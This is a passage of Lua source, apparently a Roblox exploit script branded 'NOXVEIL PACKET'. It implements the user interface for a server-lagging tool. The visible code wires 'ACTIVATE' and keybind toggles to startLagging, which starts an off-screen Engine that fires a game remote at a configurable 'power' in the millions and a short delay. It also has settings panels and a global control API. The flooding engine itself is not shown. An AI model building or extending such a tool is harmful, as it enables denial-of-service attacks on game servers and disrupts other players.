	if not silent then playSfx("Click") end
	save()
	if active then setActive(false, true) setActive(true, true) end
end

local function setUIActive(on)
	if on then
		activateLbl.Text = "DEACTIVATE"
		activateLbl.TextColor3 = C.Green
		actStroke.Color = C.Green
		actStroke.Transparency = 0
		tween(activateBtn, 0.2, { BackgroundColor3 = Color3.fromRGB(10, 36, 24) })
		statusBig.Text = "STATUS: ON"
		statusBig.TextColor3 = C.Green
	else
		activateLbl.Text = "ACTIVATE"
		activateLbl.TextColor3 = C.White
		actStroke.Color = C.Line
		actStroke.Transparency = 0.15
		tween(activateBtn, 0.2, { BackgroundColor3 = C.Raise })
		statusBig.Text = "STATUS: OFF"
		statusBig.TextColor3 = C.White
	end
end

local function startLagging()
	if lagging then return end
	if not Engine.remote then playSfx("Error") tryResolveAsync() return end
	lagging = true
	Engine.power = math.clamp(math.floor(cfg.Power), POWER_MIN, POWER_MAX)
	Engine.delay = math.clamp(cfg.Delay, DELAY_MIN, DELAY_MAX)
	Engine.start()
end

local function stopLagging()
	if not lagging then return end
	lagging = false
	Engine.stop()
end

local function setActive(v, quiet)
	v = v and true or false
	if v == active then return end
	active = v
	setUIActive(v)
	if v then startLagging() else stopLagging() end
	if not quiet then playSfx(v and "Start" or "Stop") end
	for _, fn in ipairs(hooks) do task.spawn(fn, active) end
end

bindTap(activateBtn, function()
	playSfx("Click")
	setActive(not active)
end)

local function openSettings()
	settingsOpen = true
	settings.Visible = true
	settings.Size = UDim2.fromOffset(SET_W, SET_H)
	settings.AnchorPoint = Vector2.new(0, 0)
	settings.ZIndex = 50
	local cam = workspace.CurrentCamera
	local vs = cam and cam.ViewportSize or Vector2.new(800, 600)
	local mp = main.AbsolutePosition
	local ms = main.AbsoluteSize
	local x = math.clamp(mp.X + (ms.X - SET_W) / 2, 8, math.max(8, vs.X - SET_W - 8))
	local y = math.clamp(mp.Y + ms.Y + 12, 8, math.max(8, vs.Y - SET_H - 8))
	settings.Position = UDim2.fromOffset(x, y)
	settings.BackgroundTransparency = 0
	settings.BackgroundColor3 = C.Panel
	pcall(function()
		powerBox.Text = string.format("%.1f", (cfg.Power or 4000000) / 1000000)
		delayBox.Text = string.format("%.3f", cfg.Delay or 0.10)
		keyBtn.Text = prettyKey(cfg.Key)
		statusBig.Text = active and "STATUS: ON" or "STATUS: OFF"
		statusBig.TextColor3 = active and C.Green or C.White
	end)
	pcall(playSfx, "Click")
	settings.Parent = gui
	settings.Visible = true
end

local function closeSettings()
	settingsOpen = false
	listening = false
	settings.Visible = false
	settings.Size = UDim2.fromOffset(SET_W, SET_H)
end

settingsBtn.Active = true
settingsBtn.AutoButtonColor = true
settingsBtn.Text = "Open"
settingsBtn.MouseButton1Click:Connect(function() openSettings() end)
setClose.MouseButton1Click:Connect(function() closeSettings() end)

bindTap(powerMinus, function() setPower(math.max(POWER_MIN, cfg.Power - 500000) / 1000000) end)
bindTap(powerPlus, function() setPower(math.min(POWER_MAX, cfg.Power + 500000) / 1000000) end)
powerBox.FocusLost:Connect(function()
	local n = tonumber((powerBox.Text:gsub("[^%d%.]", "")))
	if n then setPower(n) else powerBox.Text = string.format("%.1f", cfg.Power / 1000000) end
end)

bindTap(delayMinus, function() setDelay(math.max(DELAY_MIN, cfg.Delay - 0.02)) end)
bindTap(delayPlus, function() setDelay(math.min(DELAY_MAX, cfg.Delay + 0.02)) end)
delayBox.FocusLost:Connect(function()
	local n = tonumber(delayBox.Text)
	if n then setDelay(n) else delayBox.Text = string.format("%.3f", cfg.Delay) end
end)

bindTap(keyBtn, function()
	if listening then return end
	listening = true
	keyBtn.Text = "press key/button..."
	keyBtn.TextColor3 = C.Waiting
	playSfx("Keybind")
end)

bindTap(soundsBtn, function()
	cfg.Sounds = not cfg.Sounds
	soundsBtn.Text = cfg.Sounds and "ON" or "OFF"
	soundsBtn.BackgroundColor3 = cfg.Sounds and C.On or Color3.fromRGB(30, 30, 34)
	save()
	playSfx("Click")
end)

UserInputService.InputBegan:Connect(function(input, processed)
	if not input.KeyCode or input.KeyCode == Enum.KeyCode.Unknown then return end
	if listening then
		local cancelled = input.KeyCode == Enum.KeyCode.Escape
			or input.KeyCode == Enum.KeyCode.ButtonB
		listening = false
		if not cancelled then
			cfg.Key = input.KeyCode.Name
			save()
			playSfx("Keybind")
		end
		keyBtn.Text = prettyKey(cfg.Key)
		keyBtn.TextColor3 = C.White
		return
	end
	if processed then return end
	if UserInputService:GetFocusedTextBox() then return end
	if input.KeyCode == Enum.KeyCode.LeftControl then
		main.Visible = not main.Visible
		if not main.Visible then closeSettings() end
		return
	end
	if input.KeyCode.Name == cfg.Key then
		playSfx("Toggle")
		setActive(not active)
	end
end)

local pill = new("TextButton", {
	Name = "NoxveilPacketReopen",
	Size = UDim2.fromOffset(160, 34),
	Position = UDim2.new(0.5, -80, 1, -90),
	BackgroundColor3 = C.Bg,
	BorderSizePixel = 0,
	Text = "NOXVEIL PACKET",
	Font = FONT_K,
	TextSize = 12,
	TextColor3 = C.On,
	Visible = false,
	ZIndex = 100,
	Parent = gui,
}, { corner(10) })
stroke(C.Line, 0.2, 1.2).Parent = pill

bindTap(pill, function()
	main.Visible = true
	pill.Visible = false
	main.Position = UDim2.new(0.5, -MAIN_W/2, 0.5, -MAIN_H/2)
end)

main:GetPropertyChangedSignal("Visible"):Connect(function()
	pill.Visible = not main.Visible
end)

_G.NoxveilPacket = {
	On  = function(fn) table.insert(hooks, fn) end,
	Get = function() return active end,
	Set = function(v) setActive(v) end,
	Key = function() return cfg.Key end,
	SetPower = function(v) setPower(v) end,
	SetDelay = function(v) setDelay(v) end,
}

setUIActive(false)
main.Visible = true
print("[NOXVEIL DNS PACKET] loaded")